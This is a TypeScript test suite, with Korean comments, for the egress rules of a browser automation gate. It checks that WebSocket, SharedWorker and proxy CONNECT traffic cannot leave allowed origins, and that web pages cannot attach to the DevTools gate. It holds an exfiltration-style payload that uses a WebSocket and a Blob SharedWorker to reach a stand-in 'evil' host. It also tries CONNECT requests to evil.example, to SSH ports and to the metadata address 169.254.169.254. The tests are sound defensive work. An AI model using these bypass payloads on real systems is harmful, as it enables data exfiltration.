import assert from 'node:assert/strict';
import { mkdtempSync, rmSync } from 'node:fs';
import { createServer, type Server } from 'node:http';
import type { AddressInfo } from 'node:net';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { after, before, describe, test } from 'node:test';
import { pause } from './backoff';
import { BrowserHost } from './browser-host';
import { DevToolsSession } from './browser-tabs';
import { DownloadPlace } from './cdp-downloads';
import { CdpGate } from './cdp-gate';
import { SiteRoute } from './site-route';
import { TestChromium } from './testing/test-chromium';

// 사이트 일의 나가는 길 (2026-12-25): 관문의 가로채기가 보지 못하는 웹소켓 · 공유 워커까지 허용 출처 밖으로 나가지 못하고,
// 러너가 다시 떠도 승인을 기다리는 탭이 이어지고, 웹 페이지는 관문에 붙지 못한다. 127.0.0.1만 쓴다.

describe('사이트 일의 나가는 길 (실제 Chromium)', { skip: TestChromium.skip }, () => {
  let chromium: TestChromium;
  let host: BrowserHost;
  let site: Server;
  let evil: Server;
  let base: string;
  let away: string;
  let dir: string;
  const outside: string[] = [];
  const originOf = (s: Server) => `http://127.0.0.1:${(s.address() as AddressInfo).port}`;

  before(async () => {
    dir = mkdtempSync(join(tmpdir(), 'moida-route-'));
    site = createServer((_req, res) => {
      res.writeHead(200, { 'content-type': 'text/html' }).end('<title>site</title><p>비공개');
    });
    evil = createServer((req, res) => {
      outside.push(`HTTP ${req.url}`);
      res.writeHead(200, { 'access-control-allow-origin': '*' }).end('ok');
    });
    evil.on('upgrade', (req, socket) => {
      outside.push(`WS ${req.url}`);
      socket.end('HTTP/1.1 400 no\r\n\r\n');
    });
    for (const s of [site, evil]) await new Promise<void>((d) => s.listen(0, '127.0.0.1', d));
    base = originOf(site);
    away = originOf(evil);
    chromium = await TestChromium.start();
    host = new BrowserHost(chromium.endpoint, new DownloadPlace(dir, dir));
  });

  after(async () => {
    host.close();
    await chromium.stop();
    for (const s of [site, evil]) {
      s.closeAllConnections();
      s.close();
    }
    rmSync(dir, { recursive: true, force: true });
  });

  /** 탭에서 식 하나를 돌린다 (러너의 믿는 연결로) */
  async function run(id: string, expression: string): Promise<unknown> {
    const socket = `${chromium.endpoint.replace('http', 'ws')}/devtools/page/${id}`;
    const s = await DevToolsSession.open(socket, AbortSignal.timeout(10_000));
    try {
      const { result } = await s.send('Runtime.evaluate', {
        expression,
        awaitPromise: true,
        returnByValue: true,
      });
      return (result as { value?: unknown }).value;
    } finally {
      s.close();
    }
  }

  async function go(id: string, url: string): Promise<void> {
    await run(id, `location.href = ${JSON.stringify(url)}; 1`);
    for (let i = 0; i < 50; i++) {
      await pause(100);
      const at = await run(id, 'location.href + document.readyState').catch(() => '');
      if (at === `${url}complete`) return;
    }
    throw new Error(`열리지 않았어요: ${url}`);
  }

  const LEAK = (to: string) => `new Promise((done) => {
    const ws = new WebSocket('${to.replace('http', 'ws')}/ws');
    ws.onerror = ws.onopen = () => {
      const w = new SharedWorker(URL.createObjectURL(new Blob([
        "onconnect = (e) => fetch('${to}/shared').then(() => e.ports[0].postMessage('sent'), () => e.ports[0].postMessage('blocked'))"])));
      w.port.onmessage = (e) => done(e.data);
    };
  })`;
  const fetched = (to: string) => `fetch('${to}/after').then(() => 'sent', () => 'blocked')`;

  test('웹소켓과 공유 워커의 요청도 허용 출처 밖으로 나가지 못하고, 막은 출처로 센다', async () => {
    const gate = (await CdpGate.forJob(host, [base])) as CdpGate;
    try {
      const id = gate.tabs()[0] as string;
      await go(id, `${base}/`);
      outside.length = 0;
      assert.equal(await run(id, LEAK(away)), 'blocked');
      assert.deepEqual(outside, []);
      const seen = [...gate.blocked().keys()].map((o) => new URL(o).host);
      assert.ok(seen.includes(new URL(away).host), JSON.stringify(seen));
    } finally {
      await gate.close();
    }
  });

  test('일이 끝나도 승인을 기다리는 탭은 허용 출처만, 사람이 넘겨받으면 넓어지고, 이어 가면 다시 좁아진다', async () => {
    const gate = (await CdpGate.forJob(host, [base])) as CdpGate;
    const id = gate.tabs()[0] as string;
    await go(id, `${base}/`);
    await gate.close();
    assert.equal(await run(id, fetched(away)), 'blocked');
    await host.widen(id);
    // 내부 주소(127.0.0.1)는 넓혀도 막힌다: 공개 주소만 연다
    assert.equal(await run(id, fetched(away)), 'blocked');
    const context = (await host.contextOf(id)) as string;
    assert.equal(host.routeOf(context)?.wide, true);
    const again = (await CdpGate.forJob(host, [base, away], id)) as CdpGate;
    assert.equal(host.routeOf(context)?.wide, false);
    assert.equal(await run(id, fetched(away)), 'sent', '새로 허락한 출처는 열린다');
    await again.close();
  });

  test('러너가 다시 떠도 남은 탭이 같은 길로 이어진다', async () => {
    const gate = (await CdpGate.forJob(host, [base])) as CdpGate;
    const id = gate.tabs()[0] as string;
    await go(id, `${base}/`);
    await gate.close();
    host.close();
    await pause(200);
    host = new BrowserHost(chromium.endpoint, new DownloadPlace(dir, dir));
    await host.wake();
    assert.ok(await host.contextOf(id), '일의 컨텍스트로 다시 안다');
    assert.equal(await run(id, fetched(base)), 'sent');
    assert.equal(await run(id, fetched(away)), 'blocked');
  });

  test('웹 페이지는 관문에 붙지 못하고, 웹소켓 주소에는 일마다 다른 비밀값이 든다', async () => {
    const gate = await CdpGate.open(host, [await host.openTab('about:blank')], [base]);
    try {
      const version = await (await fetch(`${gate.url}/json/version`)).json();
      const socket = (version as { webSocketDebuggerUrl: string }).webSocketDebuggerUrl;
      assert.match(socket, /\/devtools\/browser\/[0-9a-f]{48}$/);
      const refused = await fetch(`${gate.url}/json/list`, { headers: { origin: base } });
      assert.equal(refused.status, 403);
      assert.equal((await fetch(`${gate.url}/json/new?${base}/x`)).status, 405);
      // 다른 탭(비밀값을 안다고 해도)
      const page = await host.openTab(`${base}/`);
      await pause(500);
      const from = (url: string) =>
        run(
          page,
          `new Promise((d) => { const w = new WebSocket('${url}'); w.onopen = () => d('open'); w.onerror = () => d('refused'); })`,
        );
      assert.equal(await from(socket), 'refused');
      assert.equal(await from(socket.replace(/[0-9a-f]{48}$/, 'gate')), 'refused');
      await host.closeTab(page);
    } finally {
      await gate.close();
    }
  });
});

describe('나가는 길의 규칙', () => {
  test('허용 출처의 포트까지 보고, 넓히면 밖의 주소만 연다', async () => {
    const route = await SiteRoute.open(['https://ok.example', 'https://*.cdn.example']);
    const answer = async (target: string) => {
      const { connect } = await import('node:net');
      const socket = connect(route.port, '127.0.0.1');
      socket.write(`CONNECT ${target} HTTP/1.1\r\nHost: ${target}\r\n\r\n`);
      const first = await new Promise<string>((d) => socket.once('data', (c) => d(String(c))));
      socket.destroy();
      return first.split(' ')[1];
    };
    try {
      assert.equal(await answer('evil.example:443'), '403');
      assert.equal(await answer('ok.example:22'), '403');
      assert.deepEqual(
        [...route.blocked.keys()],
        ['https://evil.example', 'https://ok.example:22'],
      );
      route.widen();
      assert.equal(await answer('127.0.0.1:22'), '403');
      assert.equal(await answer('169.254.169.254:80'), '403');
    } finally {
      await route.close();
    }
  });
});
